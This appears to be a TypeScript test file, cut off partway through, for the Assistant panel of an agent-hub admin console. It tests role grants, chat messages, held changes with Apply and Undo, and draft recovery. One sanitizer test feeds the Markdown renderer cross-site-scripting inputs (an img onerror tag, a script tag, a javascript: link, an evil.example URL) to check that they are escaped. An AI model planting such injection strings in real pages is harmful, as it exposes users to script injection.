import { accountFixture } from './accountFixture.js';
/**
 * The Assistant in the console (docs/dashboard-ux.md, The Assistant): the panel, the role, each change with Undo, the cards
 * in Needs you and the panel, and the Auditing filter. The console's own functions are cut out of public/app.js and run
 * against a running hub, with the agent talking over MCP as on a real one.
 */
import { describe, it, expect, beforeAll, afterAll, vi } from 'vitest';
import { HAS_ACCOUNT_PROVIDER } from './builtins.js';
import { readFileSync, mkdtempSync, mkdirSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { StreamableHTTPClientTransport } from '@modelcontextprotocol/sdk/client/streamableHttp.js';
import { buildApp, type App } from '../src/app.js';
import { testConfig, adminLogin, ADMIN_PASSWORD } from './hub.js';
import { intakeOpen } from './intake.js';
import { CARD_STATES } from '../src/assistant/cards.js';
import { cardThings } from '../src/assistant/things.js';
// @ts-expect-error plain JS test helper
import { testCa } from './test-ca.mjs';
// @ts-expect-error plain JS console module
import { mdInline, mdRender, mdPlain } from '../public/md.js';

vi.setConfig({ testTimeout: 60_000, hookTimeout: 60_000 });

// @ts-expect-error plain browser module, no types
import { createAssistantSender, rqCtxOf, rqModeWords } from '../public/asks.js';
const read = (f: string) => readFileSync(join(process.cwd(), 'public', f), 'utf8').replace(/\r\n/g, '\n');
const js = read('app.js'), html = read('index.html'), css = read('style.css');
const cut = (from: string, to: string) => { const a = js.indexOf(from), b = js.indexOf(to, a); expect(a, from).toBeGreaterThan(-1); expect(b, to).toBeGreaterThan(a); return js.slice(a, b); };
const line = (head: string) => cut(head, '\n');
const BLOCK = cut('/* ---------- The Assistant (docs/assistant.md', '/* ---------- markdown: the renderer');
const HELPERS = ['const ic = ', 'const esc = ', 'const plural = ', 'const trunc = ', 'const MON = ', 'const dt = ', 'const clock = ', 'const pill = ', 'const codeBox = ', 'const none = ', 'const txt = ', 'const kv = ', 'const cap = ',
  'const selField = ', 'const info = ', 'const switchBtn = ', 'const htmlIf = ', 'const nyLaterBtn = ', 'const nyPinBtn = '].map(line).join('\n') + '\n' + cut('const nyCardBox = ', '\n/*');

/* ---------- the hub ---------- */
const sys = { kind: 'system' as const, id: null };
let app: App, base = '', cookie = '', csrf = '', appKey = '';
/** The console's api(): the signed-in administrator, errors thrown with the hub's sentence. */
const api = async (path: string, method = 'GET', body?: unknown): Promise<any> => {
  const r = await fetch(`${base}/api${path}`, { method, headers: { 'content-type': 'application/json', cookie, 'x-csrf-token': csrf }, body: body === undefined ? undefined : JSON.stringify(body) });
  const out = (await r.json().catch(() => ({}))) as any;
  if (!r.ok) throw Object.assign(new Error(out.message || out.error || `HTTP ${r.status}`), { status: r.status, code: out.error });
  return out;
};
const post = (path: string, body: unknown = {}) => api(path, 'POST', body);
async function agent(label: string) {
  const a = app.keys.createAgent(label, null, sys);
  const k = app.keys.createSessionKey({ agentId: a.id, label }, sys);
  const connect = async () => { const c = new Client({ name: 'test', version: '1' }); await c.connect(new StreamableHTTPClientTransport(new URL(`${base}/mcp`), { requestInit: { headers: { Authorization: `Bearer ${appKey}` } } })); return c; };
  const c = await connect();
  const raw = async (name: string, args: Record<string, unknown> = {}) => (await c.callTool({ name, arguments: args })) as { isError?: boolean; structuredContent?: any; content: { text: string }[] };
  const token = (await raw('session_login', { session_key: k.secret })).structuredContent.session_token as string;
  const S = async (name: string, args: Record<string, unknown> = {}) => { const r = await raw(name, { session_token: token, ...args }); expect(r.isError, r.content.map((x) => x.text).join('\n')).toBeFalsy(); return r.structuredContent; };
  return { id: a.id, label, cred: k.credential.id, S };
}
let holder: Awaited<ReturnType<typeof agent>>, other: Awaited<ReturnType<typeof agent>>, team = '';

/* ---------- the console ---------- */
type El = Record<string, any>;
/** The Assistant block with the console's own helpers; what touches the page is recorded. */
function consoleWith(me: Record<string, unknown> = { id: 'me', role: 'admin', totp_enrolled: false, modules: [{ id: 'assistant', on: true }] }, els: Record<string, El> = {}, over: Record<string, unknown> = {}) {
  const log = { toasts: [] as [string, boolean | undefined][], reread: 0, sheets: [] as { onClose: () => void }[] };
  const S: Record<string, any> = { me, teams: [], pcs: [] };
  const receipts = new Map<string, string>();
  const names: Record<string, unknown> = {
    S, api, post, rqCtxOf, rqModeWords, createAssistantSender, moduleAssistantKinds: new Map(), enabledModuleValue: () => undefined, mdInline, mdRender, mdPlain, MU: { on: false, me: null },
    accountDraft: (ns: string, id: string, value?: string | null) => {
      const key = `${ns}:${S.me?.id}:${id}`;
      if (value === undefined) return receipts.get(key) ?? null;
      if (value === null) receipts.delete(key); else receipts.set(key, value);
      return null;
    },
    agLabel: (id: string) => (id === holder?.id ? holder.label : id === other?.id ? other.label : id),
    toast: (m: string, bad?: boolean) => log.toasts.push([m, bad]), nyAfter: async () => { log.reread++; },
    openSheet: (o: { onClose: () => void }) => { log.sheets.push(o); return { isConnected: false }; }, run: (f: () => unknown) => f(),
    $: (q: string) => els[q] ?? null, $$: () => [], document: { activeElement: null, hidden: false },
    nyHead: (r: El) => `<p class="ny-hd">${r.kind}</p>`,
    ...over,
  };
  const body = `${HELPERS}
${line('const AP_APPS = ')}${line('const initials = ')}${cut('function agAv(', '\nfunction agentPicker(')}
const AG = () => undefined;
const mdCtx = (from = '', extra = {}) => ({ alias: '', from, ...extra });
${['function mdText(', 'function mdDoc(', 'function prose('].map(line).join('\n')}
${BLOCK}
return { asstOn, asstMd, asstDiff, asstState, asstTopHtml, asstRoleHtml, asstRoleSave, asstChatHtml, asstCardHtml, asstNyCard, asstNyLoad, asstAct, asstSend, asstRead, asstSecrets, asstDraw, asstView, asstOpen, asstObjectHtml, ASST };`;
  const F = new Function(...Object.keys(names), body)(...Object.values(names)) as Record<string, any>;
  return { F, S, log };
}
const button = (what: string, id = '') => ({ dataset: { asstDo: what, id } as Record<string, string>, disabled: false, textContent: '' });
const field = (value = '') => ({ value, textContent: '', hidden: true, disabled: false });
/** A line naming what is acted on: the kind, the name and the id. */
const obj = (kind: string, name: string, id: string) => `<p class="as-obj">${kind}: <b>${name}</b> <code>${id}</code></p>`;

beforeAll(async () => {
  const dir = mkdtempSync(join(tmpdir(), 'ahasstc-'));
  mkdirSync(join(dir, 'vault'), { recursive: true });
  writeFileSync(join(dir, 'ca.pem'), testCa().caPem);
  app = await buildApp(testConfig(dir, { publicUrl: 'https://hub.test', caCertFile: join(dir, 'ca.pem') }));
  intakeOpen(app);
  await app.store.ready;
  await app.fastify.listen({ port: 0, host: '127.0.0.1' });
  base = `http://127.0.0.1:${(app.fastify.server.address() as { port: number }).port}`;
  ({ cookie, csrf } = await adminLogin(base));
  const pc = (await post('/pcs', { name: 'holder-pc' })).pc.id as string;
  appKey = app.keys.createAppKey({ machineId: pc, appName: 'claude-code', maxLiveSessions: 20 }, sys).secret;
  holder = await agent('Head of Operations'); other = await agent('Developer 2');
  team = app.teams.create({ name: 'Builders', goal: 'g', members: [{ agent_id: other.id, role: 'coordinator', credential_id: other.cred }] }, sys).id;
  app.teams.start(team, sys);
  await post('/modules/assistant', { on: true, password: ADMIN_PASSWORD });
});
afterAll(async () => { await app?.close(); });

describe('the way in', () => {
  it('shows a text-only empty conversation', () => {
    const { F } = consoleWith();
    const html = F.asstChatHtml([], null, () => '');
    expect(html).toContain('No messages yet.');
    expect(html).not.toContain('<svg');
  });
  it('the Assistant icon (rail on desktop, app bar on phones) opens Requests, for the operator whether or not the module is on', () => {
    expect(html.match(/data-go="asks" data-asks-entry[^>]*aria-label="Requests" hidden/g)).toHaveLength(2);
    expect(html).toMatch(/class="ibtn show-m" data-go="asks" data-asks-entry/);
    expect(html).not.toContain('data-asst-entry');
    const src = cut('function moduleNav(me) {', '/* A screen of a module that is off');
    const entry = { dataset: { go: 'asks', asksEntry: '' }, hidden: true };
    const nav = (me: unknown) => { new Function('$$', `${src}; return moduleNav;`)(() => [entry])(me); return entry.hidden; };
    expect(nav({ role: 'admin', modules: [{ id: 'assistant', on: true, nav: [] }] })).toBe(false);
    expect(nav({ role: 'admin', modules: [{ id: 'assistant', on: false, nav: [] }] })).toBe(false);
    expect(nav({ role: 'user', modules: [{ id: 'assistant', on: true, nav: [] }] })).toBe(true);
  });
  it('a detail screen keeps a way to Requests in its More menu; the Assistant is a choice in Requests (no "Assistant chat" item), and one click handler opens the panel from anywhere', () => {
    const bar = js.slice(js.indexOf('function setDetailBar('), js.indexOf('/* Breadcrumb'));
    expect(bar).toContain('data-dbar-more aria-label="More actions"');
    expect(js).toContain('return openMenu([...DBAR_MENU.filter((item) => !item.shortcut), ...hubMenu(true)], btn);');
    const menuSrc = js.slice(js.indexOf('const hubMenu = '), js.indexOf('/* Destructive items ask once more'));
    const requests = (role: string, detail: boolean) => {
      const went: string[] = [];
      const items = new Function('document', 'S', 'moduleActions', 'modOn', 'ideaCreateAction', 'go', 'run', 'signOut', `${menuSrc}; return hubMenu;`)(
        { documentElement: { dataset: {} } }, { me: { role } }, [], () => false, () => false, (to: string) => went.push(to), () => {}, () => {})(detail) as { label?: string; fn?: () => void }[];
      items.find((item) => item.label === 'Requests')?.fn?.();
      return went;
    };
    expect(requests('admin', true)).toEqual(['asks']);
    expect(requests('user', true)).toEqual([]);
    expect(requests('admin', false)).toEqual([]); // the page app bar has its own icon
    expect(js).not.toContain('>Assistant chat</button>');
    expect(js).not.toContain('openAssistant: ');
    const asksJs = read('asks.js');
    expect(asksJs).not.toContain('data-ql-asst>');
    expect(asksJs).not.toContain('opens the Assistant chat');
    expect(asksJs).toContain("if (e.target.closest('[data-ql-pick-asst]')) { closeSheet(); onPick({ asst: true }); return; }");
    expect(js).toContain("const asb = t.closest('[data-asst]'); if (asb) { e.preventDefault(); run(() => asstOpen(asb.dataset.asst)); return; }");
    expect(consoleWith({ role: 'admin', modules: [{ id: 'assistant', on: false }] }).F.asstOn()).toBe(false);
    expect(consoleWith().F.asstOn()).toBe(true);
  });
  it('touch screens get 44 px targets, and the panel is a side panel from 768 px', () => {
    expect(css).toMatch(/@media \(pointer:coarse\)\{\n {2}\.as \.btn,[^{]*\{min-height:var\(--h-touch\)\}/);
    expect(css).toContain('@media (min-width:768px){.sheet.asst{inset:0 0 0 auto');
  });
});

describe('what the agent writes', () => {
  it('renders as Markdown with no HTML, and shows where each link goes', () => {
    const { F } = consoleWith();
    const out = F.asstMd('**Done** <img src=x onerror=alert(1)> <script>x()</script>\n\n[the report](https://evil.example/p) and https://plain.example/q [bad](javascript:alert(1))');
    expect(out).toContain('<strong>Done</strong>');
    expect(out).not.toMatch(/<img|<script|href="javascript:/i);
    expect(out).toContain('&lt;img');
    expect(out).toContain('<span class="as-url">(https://evil.example/p)</span>');
    expect(out).not.toContain('(https://plain.example/q)</span>');
  });
});

describe('the role', () => {
  it('with no role the panel says so and offers to give it; the form asks for the password, and a code when two-factor is on', async () => {
    const { F } = consoleWith();
    const status = await api('/assistant');
    expect(F.asstTopHtml(status)).toContain('No agent holds the Assistant role.');
    const agents = (await api('/agents')).agents;
    const form = F.asstRoleHtml(status, agents.map((agent: { id: string }) => agent.id === holder.id ? { ...agent, project: 'Operations' } : agent));
    expect(form).toContain('data-asst-roleform="give"');
    expect(form).toContain('role="combobox"');
    expect(form).toContain(`data-agent-choice="${holder.id}" data-agent-project="Operations">Head of Operations</button>`);
    expect(form).toContain('type="password"');
    expect(form).not.toContain('id="asCode"');
    expect(F.asstRoleHtml(status, agents, { twofa: true })).toContain('id="asCode"');
  });
  it('a wrong password is said in the form, and the right one gives the role', async () => {
    const els = { '#asRoleErr': field(), '[type="submit"]': field(), '#asPw': field('wrong'), '#asAgent': field(holder.id) } as Record<string, El>;
    const { F, log } = consoleWith(undefined, els);
    await F.asstRoleSave({}, 'give');
    expect([els['#asRoleErr']!.hidden, els['#asPw']!.value, els['[type="submit"]']!.disabled]).toEqual([false, '', false]);
    expect(els['#asRoleErr']!.textContent).toMatch(/password/i);
    expect((await api('/assistant')).role).toBeNull();
    els['#asPw']!.value = ADMIN_PASSWORD;
    await F.asstRoleSave({}, 'give');
    expect(log.toasts.at(-1)![0]).toBe('The role is given');
    expect((await api('/assistant')).role.agent_id).toBe(holder.id);
  });
  it('shows the holder, when it ends, who gave it and its PC, with Renew, Move and Revoke', async () => {
    const { F } = consoleWith();
    const status = await api('/assistant');
    expect(F.asstTopHtml(status)).toMatch(/<b>Head of Operations<\/b><span class="meta">Role ends \d+ \w{3}, \d\d:\d\d<\/span>/);
    expect(status.role.standby).toBe(false);
    expect(F.asstTopHtml(status)).not.toContain('On standby');
    expect(F.asstTopHtml({ ...status, role: { ...status.role, standby: true } })).toContain('<span class="meta">On standby in its team; answering as Assistant only</span>');
    const view = F.asstRoleHtml(status, []);
    for (const t of ['Head of Operations', 'in 30 days', 'holder-pc', '>Renew<', '>Move to another agent<', '>Revoke<']) expect(view).toContain(t);
    expect(view).not.toContain('<form');
    const renew = F.asstRoleHtml(status, [], { form: 'renew' });
    expect(renew).toContain('Renew for 30 days');
    expect(renew).not.toContain('id="asAgent"');
    // Moving offers every other agent, never the one that holds it.
    const move = F.asstRoleHtml(status, (await api('/agents')).agents, { form: 'move' });
    expect(move).toContain(`data-agent-choice="${other.id}"`);
    expect(move).not.toContain(`data-agent-choice="${holder.id}"`);
  });
});

describe('the role, for others and when a read fails', () => {
  it('an administrator who did not give it has Give again and Revoke, and may pick the same agent', async () => {
    const { F } = consoleWith();
    const status = await api('/assistant'), theirs = { ...status, role: { ...status.role, yours: false, granted_by_name: 'Sam' } };
    const view = F.asstRoleHtml(theirs, []);
    expect(view).toContain('>Give again<');
    expect(view).toContain('Only Sam renews it.');
    expect(view).not.toMatch(/>Renew<|>Move to another agent</);
    const again = F.asstRoleHtml(theirs, (await api('/agents')).agents, { form: 'give' });
    expect(again).toContain(`data-agent-choice="${holder.id}"`);
    expect(again).toContain('>Give the role<');
  });
  it('when the agents cannot be read, the role view says why and keeps the way back', async () => {
    const els = { '#asTop': {}, '#asLog': {}, '#asSend': {}, '#asRole': { innerHTML: '', hidden: true } } as Record<string, El>;
    const { F } = consoleWith(undefined, els, { api: async () => { throw new Error('The hub did not answer.'); } });
    F.ASST.sh = { isConnected: true };
    await F.asstView('role');
    expect(els['#asRole']!.innerHTML).toContain('>Back to the chat<');
    expect(els['#asRole']!.innerHTML).toContain('The hub did not answer.');
  });
});

describe('the chat, its changes and Undo', () => {
  const body = 'Write a long report after each task, with every command you ran.';
  let directive = '';
  it('sends a message with Allow changes as chosen, and starts it off again', async () => {
    const allow = { classList: { contains: () => true, remove: vi.fn() }, setAttribute: vi.fn(), disabled: false };
    const els = { '#asText': field('Make the directive shorter.'), '#asGo': field(), '#asAllow': allow, '#asErr': field(), '#asLog': { scrollTop: 0, scrollHeight: 0 } } as Record<string, El>;
    const { F } = consoleWith(undefined, els);
    await F.asstRead();
    await F.asstSend({});
    expect([els['#asText']!.value, allow.classList.remove.mock.calls[0]![0], els['#asGo']!.disabled]).toEqual(['', 'on', false]);
    expect(allow.setAttribute).toHaveBeenCalledWith('aria-checked', 'false');
    const [q] = (await api('/assistant/requests')).requests;
    expect(q).toMatchObject({ text: 'Make the directive shorter.', allow_changes: true });
  });
  it('a held directive edit shows under its request with before, after, who it reaches, Apply now and Undo', async () => {
    directive = (await post('/directives', { title: 'Reports', body, scope: { kind: 'team', ref: team } })).directive.id;
    const [q] = (await holder.S('assistant_requests')).requests;
    await holder.S('assistant_reply', { request_id: q.id, text: 'I held a **shorter** text.' });
    await holder.S('assistant_change', { request_id: q.id, method: 'PATCH', path: `/api/directives/${directive}`, body: { body: 'Report briefly.' }, summary: 'Shorter reports' });
    const { F } = consoleWith();
    await F.asstRead();
    const out = F.asstChatHtml([...F.ASST.map.values()], null, () => holder.label);
    for (const t of ['Make the directive shorter.', 'Changes allowed', 'I held a <strong>shorter</strong> text.', 'Shorter reports', '>Held<', body, 'Report briefly.', '>Before<', '>After<', 'Reaches 1 agent', 'Developer 2', 'or when you tap Apply now.']) expect(out, t).toContain(t);
    expect(out).toMatch(/data-asst-do="apply" [^>]*>Apply now</);
    expect(out).toMatch(/data-asst-do="undo" [^>]*>Undo</);
    // Only what changed is listed, and a line from the hub's data says which directive it is.
    expect(out).not.toContain('<span class="as-k">Title</span>');
    expect(out).toContain(obj('Directive', 'Reports', directive));
  });
  it('Apply now sends it at once, and Undo puts the old text back', async () => {
    const text = () => (app.db.prepare('SELECT body FROM directives WHERE id=?').get(directive) as { body: string }).body;
    const { F, log } = consoleWith();
    await F.asstRead();
    const change = () => [...F.ASST.map.values()].flatMap((q: any) => q.changes)[0];
    await F.asstAct(button('apply', change().id));
    expect(text()).toBe('Report briefly.');
    expect([change().status, log.toasts.at(-1)![0]]).toEqual(['applied', 'Applied']);
    expect(F.asstChatHtml([...F.ASST.map.values()], null, () => holder.label)).toContain('Undo works until');
    await F.asstAct(button('undo', change().id));
    expect(text()).toBe(body);
    expect([change().status, log.toasts.at(-1)![0]]).toEqual(['undone', 'Undone']);
    const done = F.asstChatHtml([...F.ASST.map.values()], null, () => holder.label);
    expect(done).toContain('>Undone<');
    expect(done).not.toContain('data-asst-do="undo"');
    // A second Undo says what the hub says.
    await F.asstAct(button('undo', change().id));
    expect(log.toasts.at(-1)![1]).toBe(true);
  });
  it('the prompt for a new PC is fetched only on Show prompt', async () => {
    await post('/connector/versions', { version: '1.0.0' });
    await post('/connector/versions/1.0.0/approve');
    const [q] = (await holder.S('assistant_requests')).requests;
    await holder.S('assistant_onboarding', { request_id: q.id, name: 'spare-pc' });
    const { F, log } = consoleWith();
    await F.asstRead();
    const draw = () => F.asstChatHtml([...F.ASST.map.values()], null, () => holder.label, Date.now(), F.ASST.prompts);
    expect(draw()).toContain('The prompt for spare-pc is ready.');
    expect(draw()).not.toMatch(/cnc-pair-|--pair/);
    const ref = /data-asst-do="prompt" data-id="([^"]+)"/.exec(draw())![1]!;
    await F.asstAct(button('prompt', ref));
    expect(log.toasts.filter((t) => t[1])).toEqual([]);
    expect(draw()).toContain('--pair -');
    // The prompt and the code it asks for, each with its own Copy.
    expect(draw()).toMatch(/data-v="cnc-pair-[a-z2-7]{26}"/);
    expect(draw()).toContain('data-copy');
  });
  it('says where a request stands, in words', () => {
    const { F } = consoleWith();
    const now = new Date(2026, 0, 15, 12).getTime();
    const q = { voided: null, usable_until: now + 600_000, delivered_at: null, allow_changes: true, changes_made: 0 };
    expect(F.asstState(q, now)).toBe('Waiting for the agent to pick it up');
    expect(F.asstState({ ...q, usable_until: 1 }, now)).toBe('Expired before the agent picked it up');
    // An answer proves the agent has it: never "Waiting" or "Expired before" above an answer.
    expect(F.asstState({ ...q, allow_changes: false, replies: [{ text: 'Done.' }] }, now)).toBe('Picked up by the agent');
    expect(F.asstState({ ...q, usable_until: 1, replies: [{ text: 'Done.' }] }, now)).toBe('Expired · 0 changes made');
    expect(F.asstState({ ...q, delivered_at: 1, changes_made: 2 }, now)).toBe('Changes allowed until 12:10 · 2 changes made');
    expect(F.asstState({ ...q, delivered_at: 1, usable_until: 1, changes_made: 1 })).toBe('Expired · 1 change made');
    expect(F.asstState({ ...q, delivered_at: 1, allow_changes: false })).toBe('Picked up by the agent');
    expect(F.asstState({ ...q, voided: 'module_off', usable_until: null })).toBe('No longer usable: the Assistant module was switched off · 0 changes made');
  });
  it('every reason the hub ends a message for reads as words, and what was changed under it stays said', () => {
    const { F } = consoleWith();
    const hub = readFileSync(join(process.cwd(), 'src', 'assistant', 'assistant.ts'), 'utf8');
    const q = { usable_until: null, delivered_at: 1, allow_changes: true, changes_made: 2 };
    for (const why of ['module_off', 'revoked', 'moved', 'given_again', 'expired', 'operator_inactive', 'operator_sign_in_changed', 'agent_archived']) {
      expect(hub, why).toContain(`'${why}'`);
      expect(F.asstState({ ...q, voided: why }), why).toMatch(/^No longer usable: [a-zA-Z -]+ · 2 changes made$/);
    }
    expect(F.asstState({ ...q, voided: 'something_new' })).toBe('No longer usable: the role ended · 2 changes made');
    expect(F.asstState({ ...q, voided: 'revoked', allow_changes: false, changes_made: 0 })).toBe('No longer usable: the role was revoked');
  });
  it('a pause and a team setting name the team, and a pause\'s end reads as a date and time', async () => {
    const q = (await post('/assistant/requests', { text: 'Pause Builders for an hour.', allow_changes: true })).request.id;
    await holder.S('assistant_requests');
    const until = Date.now() + 3600_000;
    await holder.S('assistant_change', { request_id: q, method: 'PATCH', path: `/api/teams/${team}`, body: { lease_minutes: 90 }, summary: 'Longer lease' });
    await holder.S('assistant_change', { request_id: q, method: 'POST', path: `/api/teams/${team}/pause`, body: { until, reason: 'Quiet hour' }, summary: 'Pause for an hour' });
    const { F } = consoleWith();
    await F.asstRead();
    const out = F.asstChatHtml([F.ASST.map.get(q)], null, () => holder.label);
    expect(out.split(obj('Team', 'Builders', team))).toHaveLength(3);
    expect(out).toContain('<span class="as-k">Paused until</span>');
    expect(out).toMatch(/None<\/span> → \d+ \w{3}, \d\d:\d\d</);
    expect(out).toContain('The operator');
    expect(out).not.toContain(String(until));
    expect(out).not.toMatch(/>admin<|→ admin|paused_/);
    await post(`/teams/${team}/resume`);
  });
  it('a project change names the project, and its parent by name', async () => {
    const parent = (await post('/projects', { key: 'UMB', name: 'Umbrella' })).project.id;
    const q = (await post('/assistant/requests', { text: 'Make a project and put it under Umbrella.', allow_changes: true })).request.id;
    await holder.S('assistant_requests');
    const made = (await holder.S('assistant_change', { request_id: q, method: 'POST', path: '/api/projects', body: { key: 'KID', name: 'Child work' }, summary: 'New project' })).change;
    const id = (app.db.prepare("SELECT id FROM projects WHERE key='KID'").get() as { id: string }).id;
    await holder.S('assistant_change', { request_id: q, method: 'PATCH', path: `/api/projects/${id}`, body: { parent_id: parent }, summary: 'Move it' });
    expect(made).toBeTruthy();
    const { F } = consoleWith();
    await F.asstRead();
    const out = F.asstChatHtml([F.ASST.map.get(q)], null, () => holder.label);
    expect(out).toContain(obj('New project', 'Child work', id));
    expect(out).toContain(obj('Project', 'Child work', id));
    expect(out).toMatch(/<span class="as-k">Parent project<\/span>[^]*?→ Umbrella</);
    expect(out).not.toContain(`→ ${parent}`);
  });
  it('while a message is going, a redraw leaves Send off, it goes once, and what is typed meanwhile stays', async () => {
    let land!: (v: unknown) => void;
    const sent = vi.fn(() => new Promise((r) => { land = r; }));
    const allow = { classList: { contains: () => true, remove: vi.fn() }, setAttribute: vi.fn(), disabled: false };
    const els = { '#asText': field('Pause Builders.'), '#asGo': field(), '#asAllow': allow, '#asErr': field(), '#asWhy': field(), '#asRole': field(), '#asTop': field(), '#asSend': field(), '#asLog': { scrollTop: 0, scrollHeight: 0, clientHeight: 0, contains: () => false, innerHTML: '' } } as Record<string, El>;
    const { F } = consoleWith(undefined, els, { post: sent });
    Object.assign(F.ASST, { sh: { isConnected: true }, conversation: 'conv_fixture', status: { role: { yours: true, agent_label: 'a', expires_at: Date.now() } } });
    const first = F.asstSend({});
    F.asstDraw();
    expect([els['#asGo']!.disabled, allow.disabled, els['#asText']!.disabled]).toEqual([true, true, false]);
    // Ctrl+Enter or a second tap, also after the redraw.
    await F.asstSend({});
    els['#asText']!.value = 'And then report.';
    land({ request: { id: 'r9', conversation_id: 'conv_fixture', text: 'Pause Builders.', allow_changes: true, sent_at: 1, replies: [], changes: [], cards: [] } });
    await first;
    expect([sent.mock.calls.length, els['#asText']!.value, els['#asGo']!.disabled, allow.disabled]).toEqual([1, 'And then report.', false, false]);
  });
  it('recovers a committed message after reload and lets a deliberate next send use the edited permission', async () => {
    const conversationId = (await api('/assistant/conversation')).conversation.id as string;
    const original = { text: 'Record a single interrupted send.', allow_changes: false, conversation_id: conversationId };
    const edited = { ...original, text: 'Act after I review the log.', allow_changes: true };
    const receipts = new Map<string, string>();
    const receipt = (id: string, value?: string | null) => {
      if (value === undefined) return receipts.get(id) ?? null;
      if (value === null) receipts.delete(id); else receipts.set(id, value);
      return null;
    };
    let accepted: { id: string } | undefined;
    const first = createAssistantSender({ owner: () => 'operator', receipt, post: async (route: string, payload: unknown) => {
      accepted = (await post(route, payload)).request;
      throw new Error('Connection interrupted after submit');
    } });
    await expect(first(original)).rejects.toThrow('Connection interrupted after submit');
    expect(receipts.size).toBe(1);
    const reopened = createAssistantSender({ owner: () => 'operator', receipt, post });
    expect(await reopened(edited)).toMatchObject({ id: accepted!.id, text: original.text, allow_changes: false });
    expect(receipts.size).toBe(0);
    const next = await reopened(edited);
    expect(next).toMatchObject({ text: edited.text, allow_changes: true });
    expect(next.id).not.toBe(accepted!.id);
    expect(app.db.prepare('SELECT COUNT(*) AS n FROM assistant_requests WHERE text=?').get(original.text)).toEqual({ n: 1 });
    expect(app.db.prepare("SELECT COUNT(*) AS n FROM agent_notices WHERE kind='assistant_request' AND body LIKE ?")
      .get(`%${accepted!.id}%`)).toEqual({ n: 1 });
  });
  it('reads the next page with both cursor fields and inserts tied messages in sending order', async () => {
    const read = vi.fn(async (path: string) => {
      if (path === '/assistant/requests') return { requests: [{ id: 'm4' }, { id: 'm3' }], before: 42, before_id: 'm3' };
      if (path === '/assistant/requests?before=42&before_id=m3') return { requests: [{ id: 'm2' }, { id: 'm1' }], before: null, before_id: null };
      return {};
    });
    const { F } = consoleWith(undefined, {}, { api: read });
    await F.asstRead();
    await F.asstAct(button('older'));
    expect(read).toHaveBeenLastCalledWith('/assistant/requests?before=42&before_id=m3');
    expect([...F.ASST.map.keys()]).toEqual(['m1', 'm2', 'm3', 'm4']);
    expect(F.ASST.before).toBeNull();
  });
  /** A panel that can be closed and opened again while the hub has not answered yet: each opening has its own fields. */
  const reopened = (post: unknown) => {
    const panel = () => ({ '#asSend': {}, '#asAllow': { disabled: false, classList: { contains: () => false, remove: () => {} }, setAttribute: () => {} }, '#asText': field(), '#asGo': field(), '#asErr': field(), '#asWhy': field(),
      '#asRole': field(), '#asTop': field(), '#asLog': { scrollTop: 0, scrollHeight: 0, clientHeight: 0, contains: () => false, innerHTML: '' } }) as Record<string, El>;
    const opened: { isConnected: boolean; els: Record<string, El>; onClose?: () => void }[] = [];
    const c = consoleWith(undefined, {}, { post, setInterval: () => 0, clearInterval: () => {},
      $: (q: string, root: { els: Record<string, El> }) => root.els[q] ?? null,
      openSheet: (o: { onClose: () => void }) => { const sh = { isConnected: true, els: panel(), onClose: o.onClose }; opened.push(sh); return sh; } });
    const close = () => { const sh = opened.at(-1)!; sh.onClose!(); sh.isConnected = false; };
    return { ...c, opened, close };
  };
  it('closed and opened again while a message goes, the box is empty and the message shows once', async () => {
    let land!: () => void;
    const q = (await post('/assistant/requests', { text: 'Which teams run?', allow_changes: false })).request;
    const { F, opened, close } = reopened(() => new Promise((r) => { land = () => r({ request: q }); }));
    await F.asstOpen();
    opened[0]!.els['#asText']!.value = q.text;
    const going = F.asstSend(opened[0]);
    close();
    await F.asstOpen();
    expect(opened[1]!.els['#asText']!.value).toBe('');
    land();
    await going;
    expect([opened[1]!.els['#asText']!.value, F.ASST.draft, F.ASST.sending]).toEqual(['', '', '']);
    expect(opened[1]!.els['#asLog']!.innerHTML.split(`data-req="${q.id}"`)).toHaveLength(2);
    // Closed and opened once more, it does not come back.
    close();
    await F.asstOpen();
    expect(opened[2]!.els['#asText']!.value).toBe('');
  });
  it('a message that did not go comes back to the box, with the reason', async () => {
    let fail!: () => void;
    const hub = () => new Promise((_r, no) => { fail = () => no(new Error('The role was revoked.')); });
    const { F, opened, close, log } = reopened(hub);
    // Opened again meanwhile: back in the new box, before what was typed there since.
    await F.asstOpen();
    opened[0]!.els['#asText']!.value = 'Pause Builders.';
    let going = F.asstSend(opened[0]);
    close();
    await F.asstOpen();
    opened[1]!.els['#asText']!.value = 'And report.';
    fail();
    await going;
    expect([opened[1]!.els['#asText']!.value, opened[1]!.els['#asErr']!.textContent, opened[1]!.els['#asErr']!.hidden]).toEqual(['Pause Builders.\n\nAnd report.', 'The role was revoked.', false]);
    // Closed and left closed: the operator is told, and it waits as the draft.
    going = F.asstSend(opened[1]);
    close();
    fail();
    await going;
    expect(log.toasts.at(-1)).toEqual(['The message to the Assistant was not sent. The role was revoked.', true]);
    await F.asstOpen();
    expect(opened[2]!.els['#asText']!.value).toBe('Pause Builders.\n\nAnd report.');
    // The panel left open: the box keeps it once.
    going = F.asstSend(opened[2]);
    fail();
    await going;
    expect([opened[2]!.els['#asText']!.value, opened[2]!.els['#asErr']!.textContent]).toEqual(['Pause Builders.\n\nAnd report.', 'The role was revoked.']);
  });
  it('a message not yet sent is there when the panel is opened again, and not for another administrator', async () => {
    const els = { '#asSend': {}, '#asAllow': {}, '#asText': field(), '#asLog': { scrollTop: 0, scrollHeight: 0 } } as Record<string, El>;
    const { F, S, log } = consoleWith(undefined, els, { setInterval: () => 0, clearInterval: () => {} });
    await F.asstOpen();
    els['#asText']!.value = 'Half a thought';
    log.sheets[0]!.onClose();
    els['#asText']!.value = '';
    await F.asstOpen();
    expect(els['#asText']!.value).toBe('Half a thought');
    log.sheets[1]!.onClose();
    S.me = { ...S.me, id: 'someone-else' };
    await F.asstOpen();
    expect(els['#asText']!.value).toBe('');
  });
});

describe('cards: what stays with the operator', () => {
  it.runIf(HAS_ACCOUNT_PROVIDER)('a card shows its values as sent, and names each thing among them with its id', async () => {
    const project = (await post('/projects', { key: 'WAL', name: 'Walled' })).project.id as string;
    const q = (await post('/assistant/requests', { text: 'Give the new colleague Walled.', allow_changes: true })).request.id;
    await holder.S('assistant_requests');
    const user = (await post('/users', { username: 'colleague', display_name: 'A Colleague', role: 'member' })).user?.id as string;
    const body = { grants: [{ project_id: project, role: 'viewer' }] };
    const c = (await holder.S('assistant_change', { request_id: q, method: 'PUT', path: `${accountFixture.collection}/${user}/grants`, body, summary: 'Access' })).card.id as string;
    const { F } = consoleWith();
    await F.asstNyLoad();
